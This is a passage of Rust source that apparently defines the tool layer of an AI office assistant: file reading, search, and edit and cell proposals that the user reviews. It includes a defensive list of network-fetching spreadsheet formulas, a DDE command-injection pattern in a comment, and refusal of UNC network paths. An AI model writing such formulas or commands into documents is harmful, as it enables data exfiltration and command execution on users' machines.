//! Tools exposed to the model (no shell). Read tools: search_files, read_file, list_folder.
//! Maths tools: calculate, date_calc (see maths.rs).
//! Write tools produce proposals only: edit_file, write_text, replace_in_files,
//! set_cells, transform_each.
//! remember / define_term suggest memory entries (UI asks the user).

use super::edit::{self, ReplaceOpts};
use super::prompt::truncate_chars;
use super::types::*;
use crate::state::AppState;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use tokio_util::sync::CancellationToken;

pub const RESULT_CAP: usize = 4000;
const READ_LINES: usize = 200;

pub fn tool_schemas(docs: &[OpenDoc]) -> Vec<Value> {
    let f = |name: &str, desc: &str, props: Value, req: &[&str]| {
        json!({"type":"function","function":{"name":name,"description":desc,
            "parameters":{"type":"object","properties":props,"required":req}}})
    };
    let mut t = vec![
        f("search_files", "Search the user's files by words or meaning. Returns paths with snippets ([image] = a picture).",
          json!({"query":{"type":"string","description":"What to look for"},"limit":{"type":"integer","description":"Max results (default 8)"}}), &["query"]),
        f("read_file", "Read a file. Lines start with 'N| ' (not part of the text); offset continues.",
          json!({"path":{"type":"string"},"offset":{"type":"integer","description":"First line, 1-based"},"limit":{"type":"integer","description":"Number of lines"}}), &["path"]),
        f("list_folder", "List files and folders in a folder.",
          json!({"path":{"type":"string","description":"Absolute folder path"}}), &["path"]),
        f("calculate", "Exact calculator; use for every calculation. '.' decimals, + - * / ^ ( ), 20% = 0.2, round(x;2) like Excel, sum/avg/min/max(a;b;...).",
          json!({"expression":{"type":"string"},"expressions":{"type":"array","items":{"type":"string"}}}), &[]),
        f("date_calc", "Dates. between: days and working days from..to. add: date + days/months/working_days. holidays: Estonian public holidays of a year.",
          json!({"op":{"type":"string","enum":["between","add","holidays"]},"from":{"type":"string"},"to":{"type":"string"},
                 "date":{"type":"string"},"days":{"type":"integer"},"months":{"type":"integer"},"working_days":{"type":"integer"},"year":{"type":"integer"}}), &["op"]),
    ];
    t.push(f("write_text", "Propose Markdown text for the end/start of an open file or a new .docx/.md/.txt file.",
        json!({"path":{"type":"string","description":"Open file or new name"},"content":{"type":"string"},"at":{"type":"string","enum":["end","start"]}}), &["path","content"]));
    if docs.iter().any(|d| d.text_editable()) {
        t.push(f("edit_file", "Propose replacements in an open file. Each old_text must match exactly once.",
          json!({"path":{"type":"string"},"edits":{"type":"array","items":{"type":"object","properties":{
              "old_text":{"type":"string","description":"Exact current text"},
              "new_text":{"type":"string","description":"Replacement text"}},"required":["old_text","new_text"]}}}), &["path","edits"]));
        t.push(f("replace_in_files", "Find and replace in open files (all if no paths).",
          json!({"find":{"type":"string"},"replace":{"type":"string"},"paths":{"type":"array","items":{"type":"string"}},
                 "match_case":{"type":"boolean"},"whole_word":{"type":"boolean"},"regex":{"type":"boolean"}}), &["find","replace"]));
    }
    if docs.iter().any(|d| d.cells_editable()) {
        t.push(f("set_cells", "Propose new values for cells in an open spreadsheet. A value starting with '=' is a formula.",
          json!({"path":{"type":"string"},"sheet":{"type":"string"},"cells":{"type":"array","items":{"type":"object","properties":{
              "cell":{"type":"string","description":"Like B3"},"value":{"type":["string","number","boolean","null"]}},"required":["cell","value"]}}}),
          &["path","sheet","cells"]));
    }
    if docs.iter().any(|d| d.text_editable() || d.cells_editable()) {
        t.push(f("transform_each", "Apply one instruction (e.g. translate, shorten) to every paragraph, line or column cell of an open file.",
          json!({"path":{"type":"string"},"instruction":{"type":"string"},"unit":{"type":"string","enum":["paragraph","line","column"]},
                 "column":{"type":"string","description":"Column letter, e.g. C"},"sheet":{"type":"string"},"max_units":{"type":"integer","minimum":1,"maximum":60}}),
          &["path","instruction","unit"]));
    }
    t.push(f("remember", "Suggest saving a lasting fact about the user or their work. The user decides.",
        json!({"text":{"type":"string"}}), &["text"]));
    t.push(f("define_term", "Suggest adding a term to the user's glossary. The user decides.",
        json!({"term":{"type":"string"},"definition":{"type":"string"}}), &["term","definition"]));
    t
}

/// Parse tool-call arguments; tolerate code fences and empty strings.
pub fn parse_args(raw: &str) -> Result<Value, String> {
    let s = raw.trim();
    let s = s.strip_prefix("```json").or_else(|| s.strip_prefix("```")).unwrap_or(s);
    let s = s.strip_suffix("```").unwrap_or(s).trim();
    if s.is_empty() {
        return Ok(json!({}));
    }
    match serde_json::from_str::<Value>(s) {
        Ok(Value::Object(m)) => Ok(Value::Object(m)),
        Ok(Value::String(inner)) => parse_args(&inner),
        Ok(_) => Err("Tool arguments must be a JSON object.".into()),
        Err(e) => Err(format!("Tool arguments are not valid JSON ({e}). Send one JSON object that matches the tool's parameters.")),
    }
}

fn norm_path(p: &str) -> String {
    p.trim().replace('\\', "/").trim_end_matches('/').to_lowercase()
}

/// A qualified path identifies one file. Only a bare name can be a shorthand for a unique tab.
pub fn find_doc(docs: &[OpenDoc], path: &str) -> Option<usize> {
    let path = path.trim();
    if let Some(i) = docs.iter().position(|d| d.path == path) {
        return Some(i);
    }
    let normalized = norm_path(path);
    if path.contains(['/', '\\', ':']) {
        return docs.iter().position(|d| {
            Path::new(&d.path) == Path::new(path)
                || (norm_path(&d.path) == normalized
                    && is_network_path(path) == is_network_path(&d.path)
                    && same_file::is_same_file(&d.path, path).unwrap_or(false))
        });
    }
    let mut hits = docs.iter().enumerate().filter(|(_, d)| {
        norm_path(&d.path).rsplit('/').next() == Some(&normalized)
    });
    let (i, _) = hits.next()?;
    hits.next().is_none().then_some(i)
}

fn get_str(a: &Value, k: &str) -> Option<String> {
    a.get(k).and_then(|v| v.as_str()).map(|s| s.to_string())
}
fn get_num(a: &Value, k: &str) -> Option<usize> {
    a.get(k).and_then(|v| v.as_u64().or_else(|| v.as_f64().map(|f| f as u64)).or_else(|| v.as_str().and_then(|s| s.trim().parse().ok()))).map(|n| n as usize)
}
fn get_bool(a: &Value, k: &str) -> Option<bool> {
    a.get(k).and_then(|v| v.as_bool().or_else(|| v.as_str().map(|s| s == "true")))
}

/// Numbered, paged view of `text`.
pub fn paged_lines(text: &str, offset: Option<usize>, limit: Option<usize>) -> String {
    let lines: Vec<&str> = text.lines().collect();
    let total = lines.len();
    if total == 0 {
        return "[The file is empty.]".into();
    }
    let start = offset.unwrap_or(1).max(1);
    if start > total {
        return format!("Offset {start} is beyond end of file ({total} lines total).");
    }
    let limit = limit.unwrap_or(READ_LINES).clamp(1, 1000);
    let mut out = String::new();
    let mut last = start - 1;
    for (i, l) in lines.iter().enumerate().skip(start - 1).take(limit) {
        let line = format!("{}| {}\n", i + 1, truncate_chars(l, 1500));
        if out.len() + line.len() > RESULT_CAP && !out.is_empty() {
            break;
        }
        out.push_str(&line);
        last = i + 1;
    }
    if last < total {
        out.push_str(&format!("[Showing lines {start}-{last} of {total}. Use offset={} to read more.]", last + 1));
    }
    out
}

/// Planned proposal before ids are assigned.
#[derive(Debug, Clone)]
pub struct Planned {
    pub path: String,
    pub kind: &'static str,
    pub summary: String,
    pub hunks: Vec<(Option<String>, Option<String>, Option<CellChange>)>,
    /// Every hunk inserts its new_text at the "start" / "end" of the file.
    pub insert: Option<&'static str>,
}

pub fn not_editable_msg(docs: &[OpenDoc], path: &str, cells: bool) -> String {
    match find_doc(docs, path) {
        None => format!("File is not open in the editor: {path}. Only open files can be changed; ask the user to open it."),
        Some(i) if !docs[i].editable => format!("{} is open read-only and cannot be changed.", docs[i].path),
        Some(i) if cells => format!("{} is not a spreadsheet; use edit_file instead.", docs[i].path),
        Some(i) => format!("{} ({}) cannot be edited as text.", docs[i].path, docs[i].kind),
    }
}

/// edit_file: validates against the working copy and applies it there on success.
pub fn do_edit_file(docs: &mut [OpenDoc], args: &Value) -> Result<(Planned, String), String> {
    let a = edit::prepare_edit_args(args)?;
    let i = find_doc(docs, &a.path).filter(|&i| docs[i].text_editable()).ok_or_else(|| not_editable_msg(docs, &a.path, false))?;
    let path = docs[i].path.clone();
    // Writing into an empty file: there is no text to replace, so add it instead.
    if docs[i].text.trim().is_empty() && a.edits.iter().all(|e| e.old_text.trim().is_empty()) {
        let content: String = a.edits.iter().map(|e| e.new_text.as_str()).collect::<Vec<_>>().join("\n\n");
        return insert_planned(&mut docs[i], content, "end");
    }
    let reps = edit::plan_edits(&docs[i].text, &path, &a.edits)?;
    docs[i].text = edit::apply_replacements(&docs[i].text, &reps);
    let n = reps.len();
    let planned = Planned {
        path: path.clone(),
        kind: "text",
        summary: format!("{n} change(s)"),
        hunks: reps.into_iter().map(|r| (Some(r.old), Some(r.new), None)).collect(),
        insert: None,
    };
    Ok((planned, format!("Proposed {n} change(s) to {path}. The user will review them.")))
}

/// Most characters one insert_text / create_file call may write.
pub const MAX_WRITE_CHARS: usize = 60_000;

fn content_arg(args: &Value) -> Result<String, String> {
    let c = get_str(args, "content").or_else(|| get_str(args, "text")).unwrap_or_default();
    let c = c.trim_matches('\n').to_string();
    if c.trim().is_empty() {
        return Err("content is required: the text to write (Markdown).".into());
    }
    if c.chars().count() > MAX_WRITE_CHARS {
        return Err(format!("content is too long (max {MAX_WRITE_CHARS} characters). Write it in parts with write_text."));
    }
    Ok(c)
}

/// Add `content` at the start or end of an open document's working copy.
fn insert_planned(doc: &mut OpenDoc, content: String, at: &'static str) -> Result<(Planned, String), String> {
    let sep = if doc.text.trim().is_empty() { "" } else { "\n\n" };
    doc.text = if doc.text.trim().is_empty() {
        content.clone()
    } else if at == "start" {
        format!("{content}{sep}{}", doc.text.trim_start())
    } else {
        format!("{}{sep}{content}", doc.text.trim_end())
    };
    let n = content.chars().count();
    let planned = Planned {
        path: doc.path.clone(),
        kind: "text",
        summary: format!("Add text ({n} characters)"),
        hunks: vec![(None, Some(content), None)],
        insert: Some(at),
    };
    Ok((planned, format!("Proposed adding {n} characters at the {at} of {}. The user will review it.", doc.path)))
}

/// insert_text: add text at the start or end of an open editable file.
pub fn do_insert_text(docs: &mut [OpenDoc], args: &Value) -> Result<(Planned, String), String> {
    let path = get_str(args, "path").filter(|s| !s.trim().is_empty()).ok_or("path is required.")?;
    let i = find_doc(docs, &path).filter(|&i| docs[i].text_editable()).ok_or_else(|| not_editable_msg(docs, &path, false))?;
    let at = match get_str(args, "at").as_deref().map(str::trim) {
        None | Some("") | Some("end") => "end",
        Some("start") => "start",
        Some(o) => return Err(format!("at must be \"start\" or \"end\" (got \"{o}\"). To add text in the middle, use edit_file.")),
    };
    let content = content_arg(args)?;
    insert_planned(&mut docs[i], content, at)
}

/// File types create_file makes (the first is the default).
const CREATE_EXTS: [&str; 3] = ["docx", "md", "txt"];

/// Resolve the path for a new file: a bare name goes into `default_dir`; the extension must be
/// one of CREATE_EXTS (none → .docx). Returns (folder, file name).
pub fn new_file_target(path: &str, default_dir: Option<&Path>) -> Result<(PathBuf, String), String> {
    let raw = path.trim().trim_matches(|c| c == '"' || c == '\'');
    if raw.is_empty() {
        return Err("path is required: the new file's name, e.g. \"Report.docx\".".into());
    }
    let p = PathBuf::from(raw);
    let (dir, name) = if p.is_absolute() {
        let dir = p.parent().ok_or("path has no folder.")?.to_path_buf();
        (dir, p.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default())
    } else if p.components().count() == 1 {
        let dir = default_dir.ok_or("Give an absolute path: no folder is open to put the file in.")?.to_path_buf();
        (dir, raw.to_string())
    } else {
        return Err(format!("Use a file name or an absolute path (got \"{raw}\")."));
    };
    let name = name.trim().to_string();
    if name.is_empty() || name.starts_with('.') || name.chars().any(|c| matches!(c, '/' | '\\' | ':' | '*' | '?' | '"' | '<' | '>' | '|') || c.is_control()) {
        return Err(format!("\"{name}\" is not a valid file name."));
    }
    let ext = Path::new(&name).extension().map(|e| e.to_string_lossy().to_lowercase());
    let name = match ext.as_deref() {
        Some(e) if CREATE_EXTS.contains(&e) => name,
        Some(e) if (1..=4).contains(&e.len()) && e.chars().all(|c| c.is_ascii_alphabetic()) => {
            return Err(format!("Can only create .docx (Word), .md or .txt files, not .{e}."));
        }
        _ => format!("{name}.{}", CREATE_EXTS[0]),
    };
    Ok((dir, name))
}

pub fn do_replace_in_files(docs: &mut [OpenDoc], args: &Value) -> Result<(Vec<Planned>, String), String> {
    let o = ReplaceOpts {
        find: get_str(args, "find").ok_or("find is required.")?,
        replace: get_str(args, "replace").ok_or("replace is required.")?,
        match_case: get_bool(args, "match_case").unwrap_or(false),
        whole_word: get_bool(args, "whole_word").unwrap_or(false),
        regex: get_bool(args, "regex").unwrap_or(false),
    };
    let re = edit::build_regex(&o)?;
    let targets: Vec<usize> = match args.get("paths").and_then(|p| p.as_array()).filter(|a| !a.is_empty()) {
        Some(list) => {
            let mut v = Vec::new();
            for p in list.iter().filter_map(|p| p.as_str()) {
                let i = find_doc(docs, p).filter(|&i| docs[i].text_editable()).ok_or_else(|| not_editable_msg(docs, p, false))?;
                if !v.contains(&i) {
                    v.push(i);
                }
            }
            v
        }
        None => (0..docs.len()).filter(|&i| docs[i].text_editable()).collect(),
    };
    if targets.is_empty() {
        return Err("No open editable text files. Ask the user to open the file first.".into());
    }
    let mut planned = Vec::new();
    let mut total = 0;
    for &i in &targets {
        if docs[i].truncated {
            return Err(format!("Only part of {} is available. The full file is needed to replace all matches; no changes were proposed.", docs[i].path));
        }
        let (hunks, n) = edit::replace_hunks_counted(&docs[i].text, &re, &o, edit::MAX_MATCHES - total)?;
        if hunks.is_empty() {
            continue;
        }
        total += n;
        planned.push((i, hunks));
    }
    if planned.is_empty() {
        return Err(format!("No matches for \"{}\" in {} file(s).", o.find, targets.len()));
    }
    let mut out = Vec::new();
    let mut lines = Vec::new();
    for (i, hunks) in planned {
        docs[i].text = apply_in_order(&docs[i].text, &hunks);
        lines.push(format!("{} ({})", docs[i].path, hunks.len()));
        out.push(Planned {
            path: docs[i].path.clone(),
            kind: "text",
            summary: format!("Replace \"{}\" with \"{}\" ({}×)", truncate_chars(&o.find, 40), truncate_chars(&o.replace, 40), hunks.len()),
            hunks: hunks.into_iter().map(|(o, n)| (Some(o), Some(n), None)).collect(),
            insert: None,
        });
    }
    Ok((out, format!("Proposed {total} change(s) in {}. The user will review them.", lines.join(", "))))
}

/// Apply ordered, non-overlapping (old, new) hunks found left to right in `text`.
pub fn apply_in_order(text: &str, hunks: &[(String, String)]) -> String {
    let mut out = String::with_capacity(text.len());
    let mut cur = 0;
    for (old, new) in hunks {
        if let Some(p) = text[cur..].find(old.as_str()) {
            out.push_str(&text[cur..cur + p]);
            out.push_str(new);
            cur += p + old.len();
        }
    }
    out.push_str(&text[cur..]);
    out
}

/// Formulas that fetch from or link to the network (data exfiltration / phishing risk when a
/// prompt-injected model writes them).
pub fn risky_formula(f: &str) -> bool {
    let u = f.to_uppercase();
    ["HYPERLINK", "WEBSERVICE", "IMPORTXML", "IMPORTDATA", "IMPORTHTML", "IMPORTFEED", "IMPORTRANGE", "FILTERXML", "RTD", "DDE", "IMAGE"]
        .iter()
        .any(|name| {
            u.match_indices(name).any(|(i, _)| {
                let before_ok = u[..i].chars().next_back().is_none_or(|c| !(c.is_alphanumeric() || c == '_' || c == '.'));
                let after = u[i + name.len()..].trim_start();
                before_ok && after.starts_with('(')
            })
        })
        || u.contains("HTTP")
        || u.contains("FILE://")
        || u.contains('|') // DDE-style =cmd|' /C …'!A0
}

pub const WEB_FORMULA_WARNING: &str = "⚠ Contains a web link formula. ";

/// Any cell change with a network formula, including text that Excel evaluates as a formula
/// when it opens a CSV file (a cell starting with = + - or @, quoted or not).
pub fn cells_risky<'a>(mut cells: impl Iterator<Item = &'a CellChange>) -> bool {
    cells.any(|c| {
        c.formula.as_deref().is_some_and(risky_formula)
            || c.value.as_str().is_some_and(|v| v.trim_start().starts_with(['=', '+', '-', '@']) && risky_formula(v))
    })
}

pub fn do_set_cells(docs: &[OpenDoc], args: &Value) -> Result<(Planned, String), String> {
    let path = get_str(args, "path").ok_or("path is required.")?;
    let i = find_doc(docs, &path).filter(|&i| docs[i].cells_editable()).ok_or_else(|| not_editable_msg(docs, &path, true))?;
    let d = &docs[i];
    let sheets: Vec<&str> = d.text.lines().filter_map(|l| l.strip_prefix("## Sheet:")).map(|s| s.trim()).collect();
    let sheet = get_str(args, "sheet").filter(|s| !s.trim().is_empty()).or_else(|| (sheets.len() == 1).then(|| sheets[0].to_string())).ok_or("sheet is required.")?;
    let sheet = match sheets.iter().find(|s| s.eq_ignore_ascii_case(sheet.trim())) {
        Some(s) => s.to_string(),
        None if sheets.is_empty() => sheet,
        None => return Err(format!("Sheet \"{sheet}\" not found in {}. Sheets: {}.", d.path, sheets.join(", "))),
    };
    let mut cells_v = args.get("cells").cloned().unwrap_or(Value::Null);
    if let Value::String(s) = &cells_v {
        cells_v = serde_json::from_str(s).map_err(|_| "cells must be an array of {cell, value} objects.".to_string())?;
    }
    let items = match cells_v {
        Value::Array(a) => a,
        Value::Object(_) => vec![cells_v],
        _ => return Err("cells must be an array of {cell, value} objects.".into()),
    };
    if items.is_empty() {
        return Err("cells must contain at least one cell.".into());
    }
    let mut hunks = Vec::new();
    for (k, it) in items.iter().enumerate() {
        let cell = get_str(it, "cell").or_else(|| get_str(it, "ref")).ok_or_else(|| format!("cells[{k}].cell is required (like \"B3\")."))?;
        let cell = cell.trim().trim_start_matches('$').replace('$', "").to_uppercase();
        crate::office::coordinates(&cell).map_err(|e| format!("cells[{k}].cell {cell}: {e}"))?;
        let value = it.get("value").cloned().unwrap_or(Value::Null);
        let (value, formula) = match &value {
            Value::String(s) if s.starts_with('=') && s.len() > 1 => (Value::Null, Some(s.clone())),
            Value::Array(_) | Value::Object(_) => (Value::String(value.to_string()), None),
            _ => (value, None),
        };
        hunks.push((None, None, Some(CellChange { sheet: sheet.clone(), cell, value, formula })));
    }
    let n = hunks.len();
    let risky = cells_risky(hunks.iter().filter_map(|(_, _, c)| c.as_ref()));
    let warn = if risky { WEB_FORMULA_WARNING } else { "" };
    Ok((
        Planned { path: d.path.clone(), kind: "cells", summary: format!("{warn}{n} cell(s) in {sheet}"), hunks, insert: None },
        format!("Proposed {n} cell change(s) to {} ({sheet}). The user will review them.", d.path),
    ))
}

// ───────────────────────────── stateful execution ─────────────────────────────

pub struct ToolOutput {
    pub text: String,
    pub is_error: bool,
}

/// Mutable context for one agent run.
pub struct ToolCtx {
    pub state: Arc<AppState>,
    pub conversation_id: String,
    pub message_id: String,
    /// Working copies of open docs (edits already proposed are applied here).
    pub docs: Vec<OpenDoc>,
    pub proposals: Vec<EditProposal>,
    pub new_proposals: Vec<EditProposal>,
    pub suggestions: Vec<ChatEvent>,
    extract_cache: HashMap<PathBuf, String>,
}

impl ToolCtx {
    pub fn new(state: Arc<AppState>, conversation_id: String, message_id: String, docs: Vec<OpenDoc>) -> Self {
        Self { state, conversation_id, message_id, docs, proposals: vec![], new_proposals: vec![], suggestions: vec![], extract_cache: HashMap::new() }
    }

    fn propose(&mut self, p: Planned) {
        let insert = p.insert.map(String::from);
        let prop = EditProposal {
            id: super::store::new_id(),
            conversation_id: self.conversation_id.clone(),
            message_id: self.message_id.clone(),
            path: p.path,
            kind: p.kind.to_string(),
            summary: p.summary,
            hunks: p
                .hunks
                .into_iter()
                .map(|(o, n, c)| EditHunk { id: super::store::new_id(), old_text: o, new_text: n, cell: c, insert: insert.clone(), status: "pending".into() })
                .collect(),
        };
        self.proposals.push(prop.clone());
        self.new_proposals.push(prop);
    }

    pub async fn execute(&mut self, name: &str, args: &Value, cancel: &CancellationToken) -> ToolOutput {
        let r = match name {
            "search_files" => self.search_files(args).await,
            "read_file" => self.read_file(args).await,
            "list_folder" => self.list_folder(args),
            "calculate" => super::maths::calculate(args),
            "date_calc" => super::maths::date_calc(args),
            "edit_file" => do_edit_file(&mut self.docs, args).map(|(p, msg)| {
                self.propose(p);
                msg
            }),
            // write_text: into an open file, else a new file (insert_text / create_file: names
            // a model may guess)
            "write_text" | "insert_text" | "create_file" | "write_file" => {
                let path = get_str(args, "path").unwrap_or_default();
                let r = if find_doc(&self.docs, &path).is_some() { do_insert_text(&mut self.docs, args) } else { self.create_file(args) };
                r.map(|(p, msg)| {
                    self.propose(p);
                    msg
                })
            }
            "replace_in_files" => {
                // Regex matching + uniqueness widening is CPU-heavy on large documents.
                let mut docs = self.docs.clone();
                let a = args.clone();
                match tokio::task::spawn_blocking(move || {
                    let r = do_replace_in_files(&mut docs, &a);
                    (docs, r)
                })
                .await
                {
                    Ok((docs, r)) => r.map(|(ps, msg)| {
                        self.docs = docs;
                        ps.into_iter().for_each(|p| self.propose(p));
                        msg
                    }),
                    Err(e) => Err(format!("replace_in_files failed: {e}")),
                }
            }
            "transform_each" => super::transform::run(&self.state, &mut self.docs, args, cancel).await.map(|(proposal, summary)| {
                if let Some(p) = proposal {
                    self.propose(p);
                }
                summary
            }),
            "set_cells" => do_set_cells(&self.docs, args).map(|(p, msg)| {
                self.propose(p);
                msg
            }),
            "remember" => match get_str(args, "text").filter(|s| !s.trim().is_empty()) {
                Some(t) => {
                    self.suggestions.push(ChatEvent::MemorySuggestion { kind: "memory".into(), text: t, term: None });
                    Ok("Suggested to the user. They decide whether to save it.".into())
                }
                None => Err("text is required.".into()),
            },
            "define_term" => match (get_str(args, "term"), get_str(args, "definition")) {
                (Some(t), Some(d)) if !t.trim().is_empty() && !d.trim().is_empty() => {
                    self.suggestions.push(ChatEvent::MemorySuggestion { kind: "glossary".into(), text: d, term: Some(t) });
                    Ok("Suggested to the user. They decide whether to save it.".into())
                }
                _ => Err("term and definition are required.".into()),
            },
            other => Err(format!(
                "Tool \"{other}\" not found. Available tools: {}.",
                tool_schemas(&self.docs).iter().filter_map(|t| t["function"]["name"].as_str().map(String::from)).collect::<Vec<_>>().join(", ")
            )),
        };
        match r {
            Ok(t) => ToolOutput { text: cap_result(t), is_error: false },
            Err(e) => ToolOutput { text: cap_result(e), is_error: true },
        }
    }

    async fn search_files(&mut self, args: &Value) -> Result<String, String> {
        let q = get_str(args, "query").filter(|s| !s.trim().is_empty()).ok_or("query is required.")?;
        let limit = get_num(args, "limit").unwrap_or(8).clamp(1, 20);
        let query = crate::search::SearchQuery { text: q.clone(), limit: Some(limit), ..Default::default() };
        let hits: Vec<crate::search::SearchHit> = crate::search::search(&self.state, query).await.map_err(|e| format!("Search failed: {e}"))?;
        if hits.is_empty() {
            return Ok(format!("No results for \"{q}\". Try other words or a synonym."));
        }
        let mut out = String::new();
        for (i, h) in hits.iter().take(limit).enumerate() {
            out.push_str(&format!("{}. {}\n", i + 1, hit_line(h)));
        }
        Ok(out.trim_end().to_string())
    }

    fn access(&self) -> Access {
        let roots = { super::store::enabled_roots(&self.state.db.lock()).unwrap_or_default() };
        Access::new(roots.into_iter().map(PathBuf::from).collect(), self.docs.iter().map(|d| PathBuf::from(&d.path)).collect())
    }

    /// create_file: a new file may go into an indexed folder, a folder shown in the file tree,
    /// or the folder of an open file. Nothing is written until the user keeps the proposal.
    fn create_file(&mut self, args: &Value) -> Result<(Planned, String), String> {
        let path = get_str(args, "path").or_else(|| get_str(args, "name")).unwrap_or_default();
        let content = content_arg(args)?;
        let workspace: Vec<PathBuf> = self.state.settings().workspace_folders.iter().map(PathBuf::from).collect();
        let open_dirs: Vec<PathBuf> = self.docs.iter().filter_map(|d| Path::new(&d.path).parent().map(Path::to_path_buf)).collect();
        let active_dir = self.docs.iter().find(|d| d.active).and_then(|d| Path::new(&d.path).parent().map(Path::to_path_buf));
        let roots: Vec<PathBuf> = { super::store::enabled_roots(&self.state.db.lock()).unwrap_or_default() }.into_iter().map(PathBuf::from).collect();
        let default_dir = active_dir.or_else(|| open_dirs.first().cloned()).or_else(|| workspace.first().cloned()).or_else(|| roots.first().cloned());
        let (dir, name) = new_file_target(&path, default_dir.as_deref())?;
        let all_roots: Vec<PathBuf> = roots.into_iter().chain(workspace).chain(open_dirs).collect();
        let dir = Access::new(all_roots, vec![])
            .check(&dir.to_string_lossy())
            .map_err(|e| format!("{e} New files can go into the folders shown in the file list."))?;
        if !dir.is_dir() {
            return Err(format!("{} is not a folder.", dir.display()));
        }
        let full = dir.join(&name);
        if full.exists() || self.proposals.iter().any(|p| p.kind == "create" && Path::new(&p.path) == full) {
            return Err(format!("{} already exists. Choose another name, or open it and use write_text or edit_file.", full.display()));
        }
        let shown = full.to_string_lossy().into_owned();
        let n = content.chars().count();
        // later tool calls in this turn may add to the new file as if it were open
        self.docs.push(OpenDoc {
            path: shown.clone(),
            kind: if name.to_lowercase().ends_with(".docx") { "docx" } else if name.to_lowercase().ends_with(".md") { "markdown" } else { "text" }.into(),
            text: content.clone(),
            truncated: false,
            editable: true,
            active: false,
            dirty: true,
        });
        let planned = Planned { path: shown.clone(), kind: "create", summary: format!("New file {name}"), hunks: vec![(None, Some(content), None)], insert: Some("end") };
        Ok((planned, format!("Proposed creating {shown} ({n} characters). The user will review it; it is created when they keep it.")))
    }

    fn check_allowed(&self, path: &str) -> Result<PathBuf, String> {
        self.access().check(path)
    }

    async fn read_file(&mut self, args: &Value) -> Result<String, String> {
        let path = get_str(args, "path").or_else(|| get_str(args, "file_path")).filter(|s| !s.trim().is_empty()).ok_or("path is required.")?;
        let (offset, limit) = (get_num(args, "offset"), get_num(args, "limit"));
        if let Some(i) = find_doc(&self.docs, &path) {
            let d = &self.docs[i];
            return Ok(format!("{} (open in editor{})\n{}", d.path, if d.dirty { ", unsaved changes" } else { "" }, paged_lines(&d.text, offset, limit)));
        }
        let p = self.check_allowed(&path)?;
        if p.is_dir() {
            return Err(format!("{path} is a folder. Use list_folder."));
        }
        let ext = p.extension().map(|e| e.to_string_lossy().to_lowercase()).unwrap_or_default();
        if !crate::extract::supported(&ext) {
            return Err(format!("Cannot read .{ext} files."));
        }
        if !self.extract_cache.contains_key(&p) {
            cloud_only_check(&p)?;
        }
        let text = match self.extract_cache.get(&p) {
            Some(t) => t.clone(),
            None => {
                let p2 = p.clone();
                let t = tokio::task::spawn_blocking(move || -> anyhow::Result<String> {
                    let ex = crate::extract::extract(&p2)?;
                    let mut s = String::new();
                    for seg in ex.segments {
                        if let Some(l) = seg.locator.as_ref().map(locator_label).filter(|l| !l.is_empty()) {
                            s.push_str(&format!("[{l}]\n"));
                        }
                        s.push_str(seg.text.trim_end());
                        s.push('\n');
                    }
                    Ok(s)
                })
                .await
                .map_err(|e| e.to_string())?
                .map_err(|e| format!("Could not read {path}: {e}"))?;
                self.extract_cache.insert(p.clone(), t.clone());
                t
            }
        };
        Ok(format!("{} (read-only)\n{}", p.display(), paged_lines(&text, offset, limit)))
    }

    fn list_folder(&self, args: &Value) -> Result<String, String> {
        let path = get_str(args, "path").filter(|s| !s.trim().is_empty()).ok_or("path is required.")?;
        let p = self.check_allowed(&path)?;
        let rd = std::fs::read_dir(&p).map_err(|e| format!("Cannot list {path}: {e}"))?;
        let mut entries: Vec<(bool, String)> = rd
            .flatten()
            .filter_map(|e| {
                let name = e.file_name().to_string_lossy().into_owned();
                let dir = e.file_type().map(|t| t.is_dir()).unwrap_or(false);
                let hidden = if dir {
                    crate::indexer::scan::skip_dir(&e.path(), &name)
                } else {
                    name.starts_with('.') || name.starts_with("~$") || crate::indexer::scan::is_secret_file(&name)
                };
                (!hidden).then_some((dir, name))
            })
            .collect();
        entries.sort_by(|a, b| b.0.cmp(&a.0).then(a.1.to_lowercase().cmp(&b.1.to_lowercase())));
        let total = entries.len();
        let mut out = format!("{}\n", p.display());
        for (d, n) in entries.iter().take(200) {
            out.push_str(n);
            if *d {
                out.push('/');
            }
            out.push('\n');
        }
        if total > 200 {
            out.push_str(&format!("[Showing 200 of {total} entries.]"));
        } else if total == 0 {
            out.push_str("[Empty folder]");
        }
        Ok(out.trim_end().to_string())
    }
}

pub const CLOUD_ONLY_MSG: &str = "This file is only in the cloud (OneDrive/iCloud); open it in OfficeBuddy first to download it.";

/// Refuse to read a cloud-only placeholder (OneDrive Files On-Demand, iCloud/File Provider):
/// reading its content would download it. Files open in the editor are served from the editor
/// text and never get here. Metadata only; a stat does not trigger a download.
pub fn cloud_only_check(p: &Path) -> Result<(), String> {
    cloud_only_result(p, std::fs::metadata(p).map(|md| crate::indexer::scan::is_cloud_only(&md)).unwrap_or(false))
}

fn cloud_only_result(p: &Path, cloud: bool) -> Result<(), String> {
    if cloud {
        Err(format!("{}: {CLOUD_ONLY_MSG}", p.display()))
    } else {
        Ok(())
    }
}

// ───────────────────────────── file access rules ─────────────────────────────

/// What the model may read: everything under the enabled indexed folders (minus the indexer's
/// skip rules: hidden/dot entries, node_modules & co, secret-looking files) plus the open
/// documents themselves (only the file, not its folder).
pub struct Access {
    roots: Vec<PathBuf>,
    files: Vec<PathBuf>,
    canon_roots: Vec<PathBuf>,
    canon_files: Vec<PathBuf>,
    /// Some root or open file is itself on a network share.
    network_ok: bool,
}

/// `\\server\share`, `//server/share`, `\\?\UNC\…`, `\\.\device`: touching these makes
/// Windows authenticate to the remote host (NTLM hash leak), so they are refused before any
/// filesystem call. `\\?\C:\…` (verbatim local path) is not a network path.
pub fn is_network_path(s: &str) -> bool {
    let t = s.trim().replace('/', "\\");
    if !t.starts_with("\\\\") {
        return false;
    }
    if let Some(rest) = t.strip_prefix("\\\\?\\") {
        let b = rest.as_bytes();
        return !(b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':');
    }
    true
}

/// Resolve `.` and `..` lexically (no filesystem access). None if `..` climbs above the root.
pub fn lexical_normalize(p: &Path) -> Option<PathBuf> {
    use std::path::Component;
    let mut out = PathBuf::new();
    for c in p.components() {
        match c {
            Component::CurDir => {}
            Component::ParentDir => {
                if !out.pop() || out.as_os_str().is_empty() {
                    return None;
                }
            }
            other => out.push(other.as_os_str()),
        }
    }
    Some(out)
}

fn comp_eq(a: &std::ffi::OsStr, b: &std::ffi::OsStr) -> bool {
    // macOS and Windows file systems are case-insensitive by default.
    if cfg!(any(windows, target_os = "macos")) {
